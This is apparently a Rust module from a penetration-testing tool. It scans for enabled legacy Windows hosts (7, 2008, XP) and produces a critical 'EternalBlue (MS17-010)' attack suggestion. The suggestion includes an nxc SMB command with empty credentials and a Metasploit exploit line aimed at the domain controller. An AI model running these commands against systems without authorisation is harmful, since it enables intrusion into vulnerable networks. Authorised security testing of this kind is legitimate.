use super::*;

pub(super) fn append(result: &ScanResult, dc: &str, suggestions: &mut Vec<AttackSuggestion>) {
    // EternalBlue / legacy OS
    let has_legacy = result.computers.iter().any(|c| {
        let os = c.os.as_deref().unwrap_or("").to_lowercase();
        c.enabled && (os.contains("windows 7") || os.contains("2008") || os.contains("xp"))
    });
    if has_legacy {
        suggestions.push(AttackSuggestion {
            id: "eternalblue",
            title: "Legacy OS - potential EternalBlue (MS17-010)",
            severity: "CRITICAL",
            tool: "nxc / metasploit",
            command: format!(
                "nxc smb {dc} -u '' -p '' -M ms17-010\n\
                 # or in Metasploit:\n\
                 use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS {dc}",
                dc = dc
            ),
            why:
                "Legacy Windows detected - likely vulnerable to EternalBlue/WannaCry unless patched"
                    .into(),
        });
    }
}
